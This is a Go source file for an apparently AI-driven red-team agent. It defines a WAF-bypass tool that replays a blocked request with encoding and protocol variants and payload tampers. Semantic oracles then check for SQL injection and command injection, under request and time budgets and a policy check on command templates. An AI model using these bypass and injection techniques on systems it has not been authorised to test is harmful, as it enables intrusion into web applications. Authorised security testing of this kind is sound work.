package agent

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/traffic"
	"github.com/Autumn-27/artex/wire"
	"github.com/Autumn-27/norma/permission"
	actool "github.com/Autumn-27/norma/tool"
)

// wafBypassTimeout bounds one waf_bypass call end to end. The per-request timeout
// alone would allow 24 x 15s, so the tool needs its own wall-clock budget. It is a
// variable so a test can lower it instead of waiting a minute.
var wafBypassTimeout = 60 * time.Second

const (
	// wafBypassMaxRequests is the hard request budget of one waf_bypass call.
	wafBypassMaxRequests = wire.MaxWAFVariants
	// wafBypassConfirmDepth is how many of the protocol candidates get a semantic
	// oracle.
	wafBypassConfirmDepth = 3
	// wafBypassMaxTransportFailures stops a run after this many connection errors.
	wafBypassMaxTransportFailures = 3
	// wafBypassTimingDelayMS is the delay the sqli_timing oracle probes with.
	wafBypassTimingDelayMS = 2000
)

// wafVerifySpec names the semantic oracle that decides whether a candidate is a
// real bypass or only a different response.
type wafVerifySpec struct {
	Type     string `json:"type"` // sqli_boolean | sqli_timing | cmd_marker
	Param    string `json:"param"`
	In       string `json:"in"`
	Template string `json:"template"` // cmd_marker: exactly one {{CMD}}; sqli_timing: {delay} or {delay_ms}
}

// wafBypassInput is one bounded bypass run.
type wafBypassInput struct {
	ProfileID         int64          `json:"profile_id"`
	BlockedExchangeID string         `json:"blocked_exchange_id"`
	BenignExchangeID  string         `json:"benign_exchange_id"`
	Mode              string         `json:"mode"`
	Variants          []string       `json:"variants"`
	Tampers           []string       `json:"tampers"`
	Verify            *wafVerifySpec `json:"verify"`
	MaxRequests       int            `json:"max_requests"`
}

// wafVerifyResult is what the oracle decided.
type wafVerifyResult struct {
	Type        string   `json:"type"`
	Verdict     string   `json:"verdict"`
	Technique   string   `json:"technique,omitempty"`
	Reason      string   `json:"reason,omitempty"`
	ExchangeIDs []string `json:"exchange_ids"`
}

// wafCandidate is one tried transform with its classification.
type wafCandidate struct {
	Variant          string           `json:"variant,omitempty"`
	Tamper           string           `json:"tamper,omitempty"`
	Status           int              `json:"status,omitempty"`
	MatchesBlocked   bool             `json:"matches_blocked"`
	MatchesBenign    bool             `json:"matches_benign"`
	ExchangeID       string           `json:"exchange_id,omitempty"`
	SemanticVerified bool             `json:"semantic_verified"`
	Verify           *wafVerifyResult `json:"verify,omitempty"`
	Error            string           `json:"error,omitempty"`
}

// wafBypassOutput is the tool's answer. It names candidates, never "a bypass",
// unless a semantic oracle confirmed one.
type wafBypassOutput struct {
	// ProfileID is the id of the waf_profile fact this run wrote. Pass it back as
	// profile_id to reuse the confirmed transform; it is 0 when no semantic verdict
	// was obtained and therefore nothing was written.
	ProfileID            int64          `json:"profile_id,omitempty"`
	RequestsSent         int            `json:"requests_sent"`
	Stopped              string         `json:"stopped,omitempty"`
	Candidates           []wafCandidate `json:"candidates"`
	UnverifiedCandidates int            `json:"unverified_candidates"`
	SemanticVerified     bool           `json:"semantic_verified"`
	EvidenceIDs          []string       `json:"evidence_ids"`
	Note                 string         `json:"note,omitempty"`
}

func (t *ToolSet) wafBypassTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolWAFBypass,
		Description: "Try a bounded set of deterministic WAF parser-difference transforms on one recorded refused request, then decide with a semantic oracle whether the payload actually reached the application. " +
			"mode=protocol compiles protocol variants (charset re-encoding, Content-Type parameters, JSON \\uXXXX escapes, legal chunked framing, multipart boundary/Content-Disposition, HPP duplication); mode=payload applies payload tampers and requires verify; mode=combined does protocol first, then payload. " +
			"At most 24 requests, 60 seconds; it stops on a rate limit or three transport errors. A response that merely differs from the blocked one is a candidate, never a bypass: only semantic_verified=true (a confirmed oracle verdict) may be cited as impact. " +
			"Give blocked_exchange_id or profile_id. A confirmed run returns the id of the new profile fact as profile_id: pass it back to spend fewer requests by retrying the confirmed transform first.",
		Schema: obj(map[string]any{
			"profile_id":          map[string]any{"type": "integer", "description": "id of a waf_profile fact of this task"},
			"blocked_exchange_id": str("or the recorded exchange that was refused"),
			"benign_exchange_id":  str("optional normal exchange of the same host and route"),
			"mode":                map[string]any{"type": "string", "enum": []any{"protocol", "payload", "combined"}, "description": "default protocol"},
			"variants": map[string]any{"type": "array", "maxItems": wire.MaxWAFVariants,
				"description": "optional subset of protocol variants; default: the ones the profile recommends",
				"items":       map[string]any{"type": "string"}},
			"tampers": map[string]any{"type": "array", "maxItems": len(wire.WAFTamperRegistry),
				"description": "optional subset of payload tampers; default: the family of verify.type",
				"items":       map[string]any{"type": "string"}},
			"verify": map[string]any{
				"type": "object",
				"properties": map[string]any{
					"type":     map[string]any{"type": "string", "enum": []any{"sqli_boolean", "sqli_timing", "cmd_marker"}},
					"param":    str("the parameter the payload goes into"),
					"in":       map[string]any{"type": "string", "enum": []any{"query", "form", "json", "header", "path"}},
					"template": str("cmd_marker: the whole value with exactly one {{CMD}}; sqli_timing: the value with {delay} or {delay_ms}"),
				},
				"required": []any{"type", "param"},
			},
			"max_requests": map[string]any{"type": "integer", "minimum": 1, "maximum": wafBypassMaxRequests},
		}),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in wafBypassInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolWAFBypass + " input: " + err.Error()), nil
			}
			out, err := runWAFBypass(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolWAFBypass + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolWAFBypass + ": the result could not be encoded"), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runWAFBypass(ctx context.Context, t *ToolSet, in wafBypassInput) (*wafBypassOutput, error) {
	rec, err := redteamGate(ctx, toolWAFBypass)
	if err != nil {
		return nil, err
	}
	// The probe/recording helpers read the recorder from ctx. Attaching the
	// red-team recorder here makes every recorded exchange task evidence even
	// while global traffic capture is off.
	ctx = WithWireRecorder(ctx, rec)
	reader, taskID, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	// The wall clock, not only the request count: every request below inherits this
	// deadline, so a slow target cannot stretch one call past the budget.
	started := time.Now()
	ctx, cancel := context.WithTimeout(ctx, wafBypassTimeout)
	defer cancel()
	blocked, benign, err := wafResolveRun(ctx, t, reader, taskID, in)
	if err != nil {
		return nil, err
	}
	profile := wafProfileFromExchanges(benign, blocked)

	out := &wafBypassOutput{Candidates: []wafCandidate{}, EvidenceIDs: []string{}}
	// AC-WAF-05: a profile that does not show a refusal is not a bypass target.
	// Nothing is sent and no variant is compiled.
	if !profile.Blocked() {
		out.Stopped = "no_block_observed"
		out.Note = "the recorded exchange does not show a WAF refusal (block_kind=" + string(profile.BlockKind) + "); no variant was sent"
		return out, nil
	}

	budget := in.MaxRequests
	if budget <= 0 || budget > wafBypassMaxRequests {
		budget = wafBypassMaxRequests
	}
	mode := strings.ToLower(strings.TrimSpace(in.Mode))
	if mode == "" {
		mode = "protocol"
	}
	switch mode {
	case "protocol", "payload", "combined":
	default:
		return nil, fmt.Errorf("unknown mode %q: use protocol, payload or combined", in.Mode)
	}
	if mode != "protocol" && in.Verify == nil {
		return nil, errors.New("mode " + mode + " needs verify: a payload change without a semantic oracle is not a bypass")
	}
	if in.Verify != nil {
		if err := validateWAFVerifySpec(*in.Verify); err != nil {
			return nil, err
		}
	}

	sender := newRedteamSender(ctx, toolWAFBypass, blocked)
	// The budget is enforced inside the sender, before every send, so no oracle
	// can overrun it.
	sender.limit(budget)

	// Calibration: confirm the refusal still reproduces before spending budget on
	// transforms.
	calReq, err := sender.request(blocked)
	if err != nil {
		return nil, err
	}
	// Target gate and egress policy are checked before the first request, so a
	// refused target sends nothing at all.
	if err := validateWireRequests(ctx, toolWAFBypass, []wire.RawHTTPRequest{calReq}); err != nil {
		return nil, err
	}
	calAnswer, calShown, calErr := sender.deliver(calReq, false)
	if calShown.ExchangeID != "" {
		out.EvidenceIDs = append(out.EvidenceIDs, calShown.ExchangeID)
	}
	if calErr != nil {
		out.RequestsSent = sender.sent()
		out.Stopped = "calibration_failed"
		out.Note = "the refused request could not be replayed: " + calErr.Error()
		return out, nil
	}
	if calAnswer.Status == 429 || sender.stopped() == "rate_limit_or_bot_check" {
		out.RequestsSent = sender.sent()
		out.Stopped = "rate_limited"
		out.Note = "a rate limit answered the calibration request: back off"
		return out, nil
	}
	if !wafRefusalReproduces(calAnswer, profile, blocked) {
		out.RequestsSent = sender.sent()
		out.Stopped = "block_no_longer_reproducible"
		out.Note = "the request is not being refused any more, so no bypass can be claimed"
		return out, nil
	}
	blockedSig := wafObservedSignatureOfAnswer(calAnswer)
	benignSig := ""
	if benign.ID != "" && benign.ID != blocked.ID {
		benignSig = wafObservedSignatureOfAnswer(benign.Answer)
	}

	// Phase 1: protocol variants.
	if mode == "protocol" || mode == "combined" {
		variants := in.Variants
		if len(variants) == 0 {
			variants = wafPreferredVariants(t, in.ProfileID, profile, blocked)
		}
		if len(variants) > wire.MaxWAFVariants {
			variants = variants[:wire.MaxWAFVariants]
		}
		benignReq, berr := sender.request(benign)
		if berr != nil {
			benignReq = calReq
		}
		failures := 0
		for _, name := range variants {
			if sender.sent() >= budget || sender.stopped() != "" || ctx.Err() != nil {
				break
			}
			applied, aerr := wire.ApplyWAFProtocolVariantWithBaseline(name, calReq, benignReq)
			if aerr != nil {
				out.Candidates = append(out.Candidates, wafCandidate{Variant: name, Error: aerr.Error()})
				continue
			}
			answer, shown, derr := sender.deliver(applied, false)
			cand := wafCandidate{Variant: name, Status: answer.Status, ExchangeID: shown.ExchangeID}
			if shown.ExchangeID != "" {
				out.EvidenceIDs = append(out.EvidenceIDs, shown.ExchangeID)
			}
			if derr != nil {
				cand.Error = derr.Error()
				out.Candidates = append(out.Candidates, cand)
				if failures++; failures >= wafBypassMaxTransportFailures {
					out.Stopped = "transport_failures"
					break
				}
				continue
			}
			failures = 0
			sig := wafObservedSignatureOfAnswer(answer)
			cand.MatchesBlocked = sig == blockedSig
			cand.MatchesBenign = benignSig != "" && sig == benignSig
			out.Candidates = append(out.Candidates, cand)
			if answer.Status == 429 || sender.stopped() == "rate_limit_or_bot_check" {
				out.Stopped = "rate_limited"
				break
			}
		}
	}

	// Phase 2: payload tampers. Each one is verified; without a confirmed verdict
	// there is no candidate at all.
	if (mode == "payload" || mode == "combined") && out.Stopped == "" {
		tampers := in.Tampers
		if len(tampers) == 0 {
			tampers = wafPreferredTampers(t, in.ProfileID, in.Verify.Type)
		}
		for _, tamper := range tampers {
			if sender.sent() >= budget || sender.stopped() != "" || ctx.Err() != nil {
				break
			}
			vres := runWAFOracle(sender, blocked, benign, *in.Verify, "", tamper)
			cand := wafCandidate{Tamper: tamper, Verify: &vres}
			out.EvidenceIDs = append(out.EvidenceIDs, vres.ExchangeIDs...)
			if len(vres.ExchangeIDs) > 0 {
				cand.ExchangeID = vres.ExchangeIDs[len(vres.ExchangeIDs)-1]
			}
			if vres.Verdict == "confirmed" {
				cand.SemanticVerified = true
				out.Candidates = append(out.Candidates, cand)
				break // one confirmed transform is enough
			}
			if vres.Verdict == "not_sent" || vres.Verdict == "inconclusive" && vres.Reason != "" {
				cand.Error = vres.Reason
			}
			out.Candidates = append(out.Candidates, cand)
			if sender.stopped() == "rate_limit_or_bot_check" {
				out.Stopped = "rate_limited"
				break
			}
		}
	}

	// Phase 3: semantic verification of the protocol candidates.
	if in.Verify != nil && (mode == "protocol" || mode == "combined") && out.Stopped == "" {
		verified := 0
		for i := range out.Candidates {
			c := &out.Candidates[i]
			if c.Error != "" || c.MatchesBlocked || c.Variant == "" {
				continue
			}
			if verified >= wafBypassConfirmDepth || sender.sent() >= budget || ctx.Err() != nil {
				break
			}
			vres := runWAFOracle(sender, blocked, benign, *in.Verify, c.Variant, "")
			c.Verify = &vres
			out.EvidenceIDs = append(out.EvidenceIDs, vres.ExchangeIDs...)
			if vres.Verdict == "confirmed" {
				c.SemanticVerified = true
				verified++
			}
		}
	}

	for _, c := range out.Candidates {
		if c.SemanticVerified {
			out.SemanticVerified = true
			continue
		}
		if c.Error == "" && !c.MatchesBlocked {
			out.UnverifiedCandidates++
		}
	}
	out.RequestsSent = sender.sent()
	if out.Stopped == "" {
		// The wall clock is the binding constraint: when the budget is spent, say so
		// even if the last requests also failed because of it (a transport failure
		// caused by the deadline is still a timeout).
		switch {
		case ctx.Err() != nil || time.Since(started) >= wafBypassTimeout:
			out.Stopped = "timeout"
		case sender.exhausted():
			out.Stopped = "budget"
		case sender.stopped() != "":
			out.Stopped = sender.stopped()
		}
	}
	switch {
	case out.SemanticVerified:
		out.Note = "semantic_verified=true: a semantic oracle confirmed the payload reached the application under the recorded transform"
	case out.Stopped == "timeout":
		out.Note = "the time budget ran out: nothing more was sent. Narrow the variant set or retry later"
	case out.Stopped == "rate_limited":
		out.Note = "rate limited: back off instead of retrying"
	case out.UnverifiedCandidates > 0:
		out.Note = "unverified candidate(s) only: a different response is not a bypass. Refine verify or the transform before citing anything"
	default:
		out.Note = "no transform passed the WAF and no semantic verdict was obtained"
	}

	if t.ts != nil && out.SemanticVerified {
		out.ProfileID = wafRecordBypassFact(t, in, profile, blocked, out)
		if out.ProfileID == 0 {
			out.Note += "; the bypass result could not be recorded as a fact, so it cannot be reused by profile_id"
		}
	}
	return out, nil
}

// wafRecordBypassFact appends a new profile fact with the confirmed transforms.
// The earlier profile fact is left untouched (history is never rewritten); the
// new fact supersedes it by id.
func wafRecordBypassFact(t *ToolSet, in wafBypassInput, profile wire.WAFProfile, blocked traffic.AccessExchange, out *wafBypassOutput) int64 {
	now := time.Now()
	payload := map[string]any{
		"subtype":           db.FactSubtypeWAFProfile,
		"host":              profile.Host,
		"scheme":            profile.Scheme,
		"port":              profile.Port,
		"route_key":         profile.RouteKey,
		"block_kind":        string(profile.BlockKind),
		"block_status":      profile.BlockStatus,
		"confidence":        wire.WAFConfidenceObserved,
		"observed_at":       redteamNowRFC3339(now),
		"expires_at":        redteamNowRFC3339(now.Add(wire.WAFProfileTTL)),
		"evidence_ids":      out.EvidenceIDs,
		"seed_exchange_id":  blocked.ID,
		"semantic_verified": true,
		"bypass_requests":   out.RequestsSent,
		"source":            factSourceTargetResponse,
	}
	if len(profile.VendorHints) > 0 {
		payload["vendor_hints"] = profile.VendorHints
	}
	confirmed := make([]map[string]any, 0, wafBypassConfirmDepth)
	for _, c := range out.Candidates {
		if !c.SemanticVerified {
			continue
		}
		entry := map[string]any{}
		if c.ExchangeID != "" {
			entry["exchange_id"] = c.ExchangeID
		}
		if c.Variant != "" {
			entry["variant"] = c.Variant
		}
		if c.Tamper != "" {
			entry["tamper"] = c.Tamper
		}
		if c.Verify != nil {
			entry["oracle"] = c.Verify.Type
		}
		confirmed = append(confirmed, entry)
	}
	payload["confirmed_transforms"] = confirmed
	if in.ProfileID > 0 {
		payload["supersedes"] = in.ProfileID
	}
	id, err := t.ts.AddNode(db.KindFact, payload, 0, "confirmed", t.worker, nil)
	if err != nil {
		return 0
	}
	return id
}

// wafResolveRun resolves the refused request and its benign baseline.
func wafResolveRun(ctx context.Context, t *ToolSet, reader accessExchangeReader, taskID int64, in wafBypassInput) (traffic.AccessExchange, traffic.AccessExchange, error) {
	blockedID := strings.TrimSpace(in.BlockedExchangeID)
	benignID := strings.TrimSpace(in.BenignExchangeID)
	if blockedID == "" && in.ProfileID > 0 {
		var err error
		blockedID, benignID, err = wafProfileExchanges(t, in.ProfileID)
		if err != nil {
			return traffic.AccessExchange{}, traffic.AccessExchange{}, err
		}
		if benignID == "" {
			benignID = strings.TrimSpace(in.BenignExchangeID)
		}
	}
	if blockedID == "" {
		return traffic.AccessExchange{}, traffic.AccessExchange{}, errors.New("give blocked_exchange_id or profile_id")
	}
	blocked, err := redteamExchange(ctx, reader, taskID, blockedID)
	if err != nil {
		return traffic.AccessExchange{}, traffic.AccessExchange{}, err
	}
	benign := blocked
	if benignID != "" && benignID != blockedID {
		if benign, err = redteamExchange(ctx, reader, taskID, benignID); err != nil {
			return traffic.AccessExchange{}, traffic.AccessExchange{}, err
		}
		if traffic.AccessOrigin(benign.URL) != traffic.AccessOrigin(blocked.URL) {
			return traffic.AccessExchange{}, traffic.AccessExchange{}, errors.New("benign_exchange_id is on another origin than blocked_exchange_id")
		}
	}
	return blocked, benign, nil
}

// wafProfileExchanges reads the seed and benign exchange ids of a profile fact.
func wafProfileExchanges(t *ToolSet, profileID int64) (blockedID, benignID string, err error) {
	if t == nil || t.ts == nil {
		return "", "", errors.New("profile_id needs the exploration graph, which this run does not have")
	}
	n, gerr := t.ts.GetNode(profileID)
	if gerr != nil || n == nil {
		return "", "", fmt.Errorf("profile_id %d cannot be read", profileID)
	}
	var p struct {
		Subtype          string   `json:"subtype"`
		SeedExchangeID   string   `json:"seed_exchange_id"`
		BenignExchangeID string   `json:"benign_exchange_id"`
		EvidenceIDs      []string `json:"evidence_ids"`
		ExpiresAt        string   `json:"expires_at"`
	}
	if json.Unmarshal(n.Payload, &p) != nil {
		return "", "", fmt.Errorf("profile_id %d is not a waf_profile fact", profileID)
	}
	if p.Subtype != db.FactSubtypeWAFProfile {
		return "", "", fmt.Errorf("profile_id %d is not a waf_profile fact", profileID)
	}
	blockedID = strings.TrimSpace(p.SeedExchangeID)
	if blockedID == "" && len(p.EvidenceIDs) > 0 {
		blockedID = strings.TrimSpace(p.EvidenceIDs[len(p.EvidenceIDs)-1])
	}
	if blockedID == "" {
		return "", "", fmt.Errorf("profile_id %d has no exchange to work on", profileID)
	}
	if expires := strings.TrimSpace(p.ExpiresAt); expires != "" {
		if at, perr := time.Parse(time.RFC3339, expires); perr == nil && time.Now().After(at) {
			return "", "", fmt.Errorf("profile_id %d expired at %s; run %s again on a fresh refusal", profileID, expires, toolWAFProfile)
		}
	}
	return blockedID, strings.TrimSpace(p.BenignExchangeID), nil
}

// validateWAFVerifySpec checks the oracle request before anything is sent.
func validateWAFVerifySpec(v wafVerifySpec) error {
	switch strings.ToLower(strings.TrimSpace(v.Type)) {
	case "sqli_boolean":
		if strings.TrimSpace(v.Param) == "" {
			return errors.New("verify.param is required for sqli_boolean")
		}
	case "sqli_timing":
		if strings.TrimSpace(v.Param) == "" {
			return errors.New("verify.param is required for sqli_timing")
		}
		if !strings.Contains(v.Template, "{delay}") && !strings.Contains(v.Template, "{delay_ms}") {
			return errors.New("verify.template needs {delay} or {delay_ms} for sqli_timing")
		}
	case "cmd_marker":
		if category, reason := redteamTemplateRefusal(v.Template); category != "" {
			return fmt.Errorf("verify.template refused by policy (%s): %s", category, reason)
		}
	default:
		return fmt.Errorf("unknown verify.type %q: use sqli_boolean, sqli_timing or cmd_marker", v.Type)
	}
	return nil
}

func wafDefaultTampersFor(oracleType string) []string {
	switch strings.ToLower(strings.TrimSpace(oracleType)) {
	case "cmd_marker":
		return wire.WAFTamperNames("cmd")
	case "sqli_boolean", "sqli_timing":
		return wire.WAFTamperNames("sqli")
	}
	return nil
}

// wafRefusalReproduces reports whether the calibration answer is still a refusal.
// wafRefusalReproduces reports whether the calibration answer is still the same
// refusal the profile recorded. A bare 503 is not a refusal: it counts only when
// the profile already classified it as a challenge or a rate limit.
func wafRefusalReproduces(answer traffic.AccessAnswer, profile wire.WAFProfile, blocked traffic.AccessExchange) bool {
	if !profile.Blocked() && profile.BlockKind != wire.WAFBlockRateLimited {
		return false
	}
	switch answer.Status {
	case 403, 406, 429:
		return true
	case 503:
		return profile.BlockKind == wire.WAFBlockChallenge || profile.BlockKind == wire.WAFBlockRateLimited
	}
	if profile.BlockSignature != "" && wafObservedSignatureOfAnswer(answer) == profile.BlockSignature {
		return true
	}
	return wafObservedSignatureOfAnswer(answer) == wafObservedSignatureOfAnswer(blocked.Answer)
}

func wafObservedSignatureOfAnswer(answer traffic.AccessAnswer) string {
	return wire.WAFObservedSignature(wire.WAFObservedResponse{
		Status:  answer.Status,
		Headers: wafHeadersOf(answer.Headers),
		Body:    answer.Body,
	})
}

// wafConfirmedTransforms reads the variants and tampers a previous run already
// verified for this profile, so a repeat run spends fewer requests.
func wafConfirmedTransforms(t *ToolSet, profileID int64) (variants, tampers []string) {
	if t == nil || t.ts == nil || profileID <= 0 {
		return nil, nil
	}
	n, err := t.ts.GetNode(profileID)
	if err != nil || n == nil {
		return nil, nil
	}
	var p struct {
		Confirmed []struct {
			Variant string `json:"variant"`
			Tamper  string `json:"tamper"`
		} `json:"confirmed_transforms"`
	}
	if json.Unmarshal(n.Payload, &p) != nil {
		return nil, nil
	}
	for _, c := range p.Confirmed {
		if v := strings.TrimSpace(c.Variant); v != "" {
			variants = append(variants, v)
		}
		if tp := strings.TrimSpace(c.Tamper); tp != "" {
			tampers = append(tampers, tp)
		}
	}
	return variants, tampers
}

// wafPreferredVariants puts the previously confirmed variants first, then the
// ones the profile recommends, without duplicates.
func wafPreferredVariants(t *ToolSet, profileID int64, profile wire.WAFProfile, blocked traffic.AccessExchange) []string {
	confirmed, _ := wafConfirmedTransforms(t, profileID)
	out := make([]string, 0, len(confirmed)+4)
	seen := map[string]bool{}
	add := func(names []string) {
		for _, name := range names {
			if name == "" || seen[name] {
				continue
			}
			seen[name] = true
			out = append(out, name)
		}
	}
	add(confirmed)
	add(wire.RecommendedWAFVariants(profile, string(wire.WAFBodyKindFor(wafRequestOf(blocked)))))
	if len(out) > wire.MaxWAFVariants {
		out = out[:wire.MaxWAFVariants]
	}
	return out
}

// wafPreferredTampers puts the previously confirmed tampers first.
func wafPreferredTampers(t *ToolSet, profileID int64, oracleType string) []string {
	_, confirmed := wafConfirmedTransforms(t, profileID)
	defaults := wafDefaultTampersFor(oracleType)
	if len(confirmed) == 0 {
		return defaults
	}
	out := make([]string, 0, len(confirmed)+len(defaults))
	seen := map[string]bool{}
	for _, name := range append(append([]string{}, confirmed...), defaults...) {
		if name == "" || seen[name] {
			continue
		}
		seen[name] = true
		out = append(out, name)
	}
	return out
}

// --- semantic oracles ---

// redteamOracleSender applies one transform (protocol variant and/or payload
// tamper) to every request an oracle builds, so the verdict is obtained under
// the same encoding that crossed the WAF.
type redteamOracleSender struct {
	s       *redteamSender
	base    traffic.AccessExchange
	benign  traffic.AccessExchange
	in      string
	param   string
	variant string
	tamper  string
}

func (o *redteamOracleSender) send(value string) (traffic.AccessAnswer, string, error) {
	if o.tamper != "" {
		tampered, err := wire.ApplyWAFPayloadTamper(o.tamper, value)
		if err != nil {
			return traffic.AccessAnswer{}, "", err
		}
		value = tampered
	}
	x, err := traffic.WithProbeValue(o.base, o.in, o.param, value)
	if err != nil {
		return traffic.AccessAnswer{}, "", err
	}
	req, err := o.s.request(x)
	if err != nil {
		return traffic.AccessAnswer{}, "", err
	}
	if o.variant != "" {
		benignReq, berr := o.s.request(o.benign)
		if berr != nil {
			benignReq = req
		}
		applied, aerr := wire.ApplyWAFProtocolVariantWithBaseline(o.variant, req, benignReq)
		if aerr != nil {
			return traffic.AccessAnswer{}, "", fmt.Errorf("variant %q cannot be applied to an oracle request: %w", o.variant, aerr)
		}
		req = applied
	}
	answer, shown, err := o.s.deliver(req, true)
	return answer, shown.ExchangeID, err
}

// runWAFOracle decides whether the transform really carried the payload through.
func runWAFOracle(sender *redteamSender, blocked, benign traffic.AccessExchange, spec wafVerifySpec, variant, tamper string) wafVerifyResult {
	out := wafVerifyResult{Type: strings.ToLower(strings.TrimSpace(spec.Type)), ExchangeIDs: []string{}}
	oracle := &redteamOracleSender{s: sender, base: blocked, benign: benign, variant: variant, tamper: tamper}
	switch out.Type {
	case "cmd_marker":
		place := strings.TrimSpace(spec.In)
		if place == "" {
			place = traffic.ProbeInQuery
		}
		if found, _, err := traffic.FindProbeValue(blocked, spec.In, spec.Param); err == nil {
			place = found
		}
		oracle.in, oracle.param = place, spec.Param
		verdict := runCommandMarker(
			func(outNonce, inNonce string) (string, error) {
				rendered := strings.Replace(spec.Template, "{{CMD}}", MarkerShellCommand(outNonce, inNonce), 1)
				if category, reason := redteamRenderedRefusal(rendered); category != "" {
					return "", fmt.Errorf("the rendered command was refused by policy (%s): %s", category, reason)
				}
				return rendered, nil
			},
			func(_ int, rendered string) (traffic.AccessAnswer, string, error) {
				return oracle.send(rendered)
			})
		out.Verdict, out.Reason, out.ExchangeIDs = verdict.Verdict, verdict.Reason, verdict.ExchangeIDs
	case "sqli_boolean":
		place, original, err := traffic.FindProbeValue(blocked, spec.In, spec.Param)
		if err != nil {
			out.Verdict, out.Reason = "inconclusive", "the parameter could not be located: "+err.Error()
			return out
		}
		oracle.in, oracle.param = place, spec.Param
		verdict := redteamBoolOracle(oracle, original)
		out.Verdict, out.Technique, out.Reason = verdict.verdict, verdict.technique, verdict.reason
		out.ExchangeIDs = verdict.exchangeIDs
	case "sqli_timing":
		place, _, err := traffic.FindProbeValue(blocked, spec.In, spec.Param)
		if err != nil {
			out.Verdict, out.Reason = "inconclusive", "the parameter could not be located: "+err.Error()
			return out
		}
		oracle.in, oracle.param = place, spec.Param
		render := func(delayMS int64) string {
			return strings.NewReplacer(
				"{delay_ms}", strconv.FormatInt(delayMS, 10),
				"{delay}", strconv.FormatInt(delayMS/1000, 10),
			).Replace(spec.Template)
		}
		var blockedAnswers []traffic.AccessAnswer
		res := verifyTiming(wafBypassTimingDelayMS, func(_ string, delayMS int64) (int64, string) {
			start := time.Now()
			answer, id, err := oracle.send(render(delayMS))
			if id != "" {
				out.ExchangeIDs = append(out.ExchangeIDs, id)
			}
			if err != nil {
				return 0, err.Error()
			}
			if answer.Status == 429 {
				return 0, "a rate limit answered the delayed value"
			}
			if delayMS == 0 {
				blockedAnswers = append(blockedAnswers, answer)
			} else if len(blockedAnswers) > 0 && traffic.ProbeBlocked(blockedAnswers[0], answer) {
				return 0, "a filter answered the delayed value"
			}
			return time.Since(start).Milliseconds(), ""
		})
		out.Verdict, out.Reason = res.verdict, res.reason
	default:
		out.Verdict, out.Reason = "inconclusive", "unknown oracle type"
	}
	if out.ExchangeIDs == nil {
		out.ExchangeIDs = []string{}
	}
	return out
}

// boolOracleVerdict is the boolean/error-based SQLi decision.
type boolOracleVerdict struct {
	verdict     string
	technique   string
	reason      string
	exchangeIDs []string
}

// redteamBoolOracle decides whether one parameter is a working SQL injection
// under the current transform. Only an error-based difference that held twice is
// "confirmed"; an evaluated expression is "likely" and is not evidence.
func redteamBoolOracle(oracle *redteamOracleSender, original string) boolOracleVerdict {
	out := boolOracleVerdict{verdict: "inconclusive", exchangeIDs: []string{}}
	send := func(value string) (traffic.AccessAnswer, traffic.ProbePage, bool) {
		answer, id, err := oracle.send(value)
		if id != "" {
			out.exchangeIDs = append(out.exchangeIDs, id)
		}
		if err != nil {
			out.reason = "a probe request was not completed: " + err.Error()
			return traffic.AccessAnswer{}, traffic.ProbePage{}, false
		}
		page := traffic.NewProbePage(answer, value, original)
		if page.Unusable {
			out.reason = "the response structure is too large to compare"
			return traffic.AccessAnswer{}, traffic.ProbePage{}, false
		}
		return answer, page, true
	}
	first, firstPage, ok := send(original)
	if !ok {
		return out
	}
	if first.Status >= 500 {
		out.reason = "the original value already fails with status " + strconv.Itoa(first.Status)
		return out
	}
	_, secondPage, ok := send(original)
	if !ok {
		return out
	}
	baseline := traffic.NewProbeBaseline(firstPage, secondPage)
	if !baseline.Stable {
		out.verdict, out.reason = "inconclusive", "the page changes by itself too much to compare"
		return out
	}
	broken := original + "'"
	brokenAnswer, brokenPage, ok := send(broken)
	if !ok {
		return out
	}
	baseErr := traffic.SQLErrorIn(first.Body)
	brokenErr := traffic.SQLErrorIn(brokenAnswer.Body)
	if traffic.ProbeBlocked(first, brokenAnswer) {
		out.verdict, out.reason = "filtered", "a filter answered the unbalanced value"
		return out
	}
	for _, repair := range []string{original + "''", original + "'||'", original + "' '"} {
		answer, page, ok := send(repair)
		if !ok {
			return out
		}
		if traffic.ProbeBlocked(first, answer) {
			continue
		}
		if brokenErr != "" && brokenErr != baseErr && traffic.SQLErrorIn(answer.Body) == baseErr && answer.Status == first.Status {
			// Error-based: the pair has to hold a second time.
			again, _, ok := send(broken)
			if !ok {
				return out
			}
			if traffic.SQLErrorIn(again.Body) != brokenErr {
				continue
			}
			out.verdict, out.technique = "confirmed", "error_based"
			out.reason = "the unbalanced value causes a database error and the balanced value does not, twice"
			return out
		}
		if baseline.Same(page) && !baseline.Same(brokenPage) {
			out.verdict, out.technique = "likely", "evaluated_expression"
			out.reason = "the balanced value answers like the original value and the unbalanced one does not: the target evaluates the value"
			return out
		}
	}
	if baseline.Same(brokenPage) {
		out.verdict, out.reason = "not_detected", "the unbalanced value did not change the answer"
	}
	return out
}
